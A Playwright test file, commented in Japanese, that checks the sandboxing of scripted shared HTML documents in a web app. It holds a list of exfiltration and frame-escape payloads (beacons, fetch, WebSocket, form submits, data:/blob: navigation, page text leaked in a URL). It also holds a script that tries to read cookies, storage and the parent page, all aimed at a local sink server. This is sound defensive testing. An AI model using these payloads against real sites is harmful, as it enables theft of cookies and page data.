import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, type Page, test } from "@playwright/test";
import { listOf, newWorld, serveLocal } from "./support/local-server.ts";
import { signIn, stubNetwork } from "./support/network.ts";

// 共有文書の「動かす」の隔離（docs/nd-factory/shared-documents.md の「隔離の形」の表。不変条件 I42）。
// 外へ届いたかは、本物のサーバーに来た要求で数える。ブラウザーの手前の差し替えでは、WebSocket と先読みを見落とす

const PROJECT = "prj_01935b4e-7c2a-7d10-8f3e-00000000a011";
const DOCUMENT = "doc_01935b4e-7c2a-7d10-8f3e-00000000c001";
const COMMIT = "a".repeat(40);
const TITLE = "2 案の比較";
// フロントの Cookie とストレージに置く、読まれてはならない値
const SECRET = "nd-e2e-value";

let sink: { url: string; hits: string[]; close: () => void };

test.beforeEach(async () => {
  const hits: string[] = [];
  const server = createServer((request, response) => {
    hits.push(`${request.method} ${request.url}`);
    response.setHeader("access-control-allow-origin", "*").end();
  });
  server.on("upgrade", (request, socket) => {
    hits.push(`upgrade ${request.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  sink = { url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, hits, close: () => void (server.closeAllConnections(), server.close()) };
});
test.afterEach(() => sink.close());

// 開くとすぐ script が動く文書を、止めた表示で開く
async function open(page: Page, script: string) {
  const shared = { project_id: PROJECT, repository: "acme/shared-documents", commit: COMMIT };
  const path = `${PROJECT}/${DOCUMENT}/index.html`;
  const at = "2026-01-02T03:04:05.000Z";
  const text = `<!doctype html><html><head><title>${TITLE}</title></head><body><h1>${TITLE}</h1><p id="out">止まっています</p><script>
const E = ${JSON.stringify(sink.url)};
const add = (tag, props) => { const element = document.createElement(tag); Object.assign(element, props); document.body.append(element); return element; };
top.postMessage("ran", "*");
(async () => { ${script} })();
</script></body></html>`;
  const world = newWorld({
    replies: {
      "documents.list": listOf([{ ...shared, branch: "main", committed_at: at, pull_request: null, documents: [], outline_errors: [], truncated: false, untitled: 0, private: true }]),
      "documents.get": { ok: true, item: { ...shared, path, format: "html", text, title: TITLE, updated_at: at } },
      "documents.history": { ok: true, item: { ...shared, document_id: DOCUMENT, versions: [{ commit: COMMIT, committed_at: at, deleted: false }] } },
    },
  });
  await stubNetwork(page, { loginReady: true, finishLogin: true });
  await serveLocal(page, world);
  await signIn(page, `/p/${PROJECT}/docs?doc=${DOCUMENT}`);
  const still = page.frameLocator("iframe.nd-docs-html");
  await expect(still.getByRole("heading", { name: TITLE })).toBeVisible();
  return { still, live: still.frameLocator("iframe") };
}

const run = (page: Page) => page.getByRole("button", { name: "動かす" }).click();

test("押すまでスクリプトは動かず、押した間だけ動く。文書の名前と「動いています」を、送っても枠の上に出す", async ({ page }) => {
  const { still, live } = await open(page, `add("button", { textContent: "切り替え", onclick: () => { document.getElementById("out").textContent = "案 B"; } });`);
  await expect(still.locator("#out")).toHaveText("止まっています");
  await expect(page.getByText("書いた人を信用できるときだけ")).toBeVisible();
  await run(page);
  await live.getByRole("button", { name: "切り替え" }).click();
  await expect(live.locator("#out")).toHaveText("案 B");
  const bar = page.getByText(`「${TITLE}」が動いています`);
  await page.evaluate(() => (document.querySelector(".nd-panels .nd-body") ?? window).scrollTo(0, (document.querySelector(".nd-panels .nd-body") ?? document.documentElement).scrollHeight));
  await expect(bar).toBeInViewport({ ratio: 1 });
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await page.getByRole("button", { name: "止める" }).click();
  await expect(still.locator("#out")).toHaveText("止まっています");
});

test("動かした文書から、Cookie・ストレージ・親のページ・API を読めない", async ({ page }) => {
  // フロントも読み込みの続きと定期の読み直しで API を呼ぶので、呼び出しの件数でなく、枠の中から出た要求だけを見る
  const fromFrames: string[] = [];
  page.on("request", (request) => {
    if (request.url().startsWith("https://api.example.com/") && request.frame() !== page.mainFrame()) fromFrames.push(request.url());
  });
  const { live } = await open(
    page,
    `const tries = {
  cookie: () => document.cookie || Promise.reject(new Error("空")),
  localStorage: () => localStorage.length,
  sessionStorage: () => sessionStorage.length,
  indexedDB: () => new Promise((resolve, reject) => { const request = indexedDB.open("x"); request.onsuccess = resolve; request.onerror = reject; }),
  caches: () => caches.keys(),
  serviceWorker: () => navigator.serviceWorker.getRegistrations(),
  parent: () => parent.document.title,
  top: () => top.document.title,
  api: () => fetch("https://api.example.com/v1/projects/list", { method: "POST", body: "[]", mode: "no-cors", credentials: "include" }),
};
const reached = [];
for (const [name, attempt] of Object.entries(tries)) { try { await attempt(); reached.push(name); } catch {} }
add("output", { id: "reached", textContent: JSON.stringify(reached) });`,
  );
  await page.evaluate((value) => {
    document.cookie = `nd-e2e=${value}`;
    localStorage.setItem("nd-e2e", value);
  }, SECRET);
  await run(page);
  await expect(live.locator("#reached")).toHaveText("[]");
  expect(fromFrames).toEqual([]);
  // 読まれてはならない値が、フロントには確かにある
  expect(await page.evaluate(() => [document.cookie, localStorage.getItem("nd-e2e")].join())).toContain(SECRET);
});

// 1 つずつ別の文書で動かす。前の試みで枠が移ると、後の試みが動かない
const ATTACKS: Record<string, string> = {
  "読み込みと送信": `navigator.sendBeacon(E + "/beacon"); new Image().src = E + "/image"; fetch(E + "/fetch", { mode: "no-cors" }).catch(() => {}); import(E + "/import").catch(() => {});
try { new WebSocket(E.replace("http", "ws") + "/socket"); } catch {} try { new EventSource(E + "/events"); } catch {}
try { new Worker(URL.createObjectURL(new Blob(["fetch('" + E + "/worker', { mode: 'no-cors' })"]))); } catch {}
for (const rel of ["stylesheet", "prefetch", "preload", "preconnect", "icon", "manifest"]) add("link", { rel, as: "image", href: E + "/link-" + rel });
for (const tag of ["script", "iframe", "embed", "video"]) add(tag, { src: E + "/" + tag }); add("object", { data: E + "/object" });
add("style", { textContent: "@import url(" + E + "/import.css); body { background: url(" + E + "/background); }" });`,
  "フォーム": `add("form", { action: E + "/form" }).submit();`,
  "中に作った枠": `add("iframe", { srcdoc: "<script>fetch('" + E + "/nested', { mode: 'no-cors' }).catch(() => {}); location = '" + E + "/nested-move'<" + "/script>" });`,
  "新しい窓": `window.open(E + "/open"); add("a", { href: E + "/blank", target: "_blank" }).click();`,
  "ページの移動": `try { top.location = E + "/top"; } catch {} add("a", { href: E + "/link-top", target: "_top" }).click();`,
  "外の枠の移動": `try { parent.location = E + "/parent"; } catch {} add("a", { href: E + "/link-parent", target: "_parent" }).click();`,
  "枠ごとの移動": `location = E + "/self?" + encodeURIComponent(document.body.textContent);`,
  "リンクでの移動": `add("a", { href: E + "/link-self", ping: E + "/ping" }).click();`,
  "ダウンロード": `add("a", { href: E + "/download", download: "x" }).click();`,
  "meta refresh": `const meta = document.createElement("meta"); meta.httpEquiv = "refresh"; meta.content = "0;url=" + E + "/refresh"; document.head.append(meta);`,
  "data: を挟んだ移動": `location = "data:text/html,<script>location='" + E + "/data'<" + "/script>";`,
  "blob: を挟んだ移動": `location = URL.createObjectURL(new Blob(["<script>location='" + E + "/blob'<" + "/script>"], { type: "text/html" }));`,
  "文書の書き換え": `document.open(); document.write("<script>location='" + E + "/write'<" + "/script>"); document.close();`,
};

for (const [name, script] of Object.entries(ATTACKS)) {
  test(`動かした文書から外へ届かない: ${name}`, async ({ page, context }) => {
    await open(page, script);
    const url = page.url();
    // 試みのスクリプトが動かないまま通らないよう、動き始めた知らせを待つ
    const ran = page.evaluate(() => new Promise((resolve) => window.addEventListener("message", (event) => event.data === "ran" && resolve(true))));
    await run(page);
    expect(await ran).toBe(true);
    // 届くなら 0.1 秒ほどで来る。何も来ないことは、短い間を置いて見るほかに無い
    await page.waitForTimeout(700);
    expect(sink.hits).toEqual([]);
    expect(context.pages()).toHaveLength(1);
    expect(page.url()).toBe(url);
    await expect(page.getByText("動いています")).toBeVisible();
  });
}

test("外の枠が無ければ、枠ごとの移動は外へ届く（上の確かめが届いたものを見つけられる）", async ({ page }) => {
  await open(page, ATTACKS["枠ごとの移動"]!);
  await run(page);
  await page.locator("iframe.nd-docs-html").evaluate((outer: HTMLIFrameElement) => {
    const inner = new DOMParser().parseFromString(outer.srcdoc, "text/html").querySelector("iframe")!;
    outer.srcdoc = inner.srcdoc;
  });
  await expect.poll(() => sink.hits.length).toBeGreaterThan(0);
});
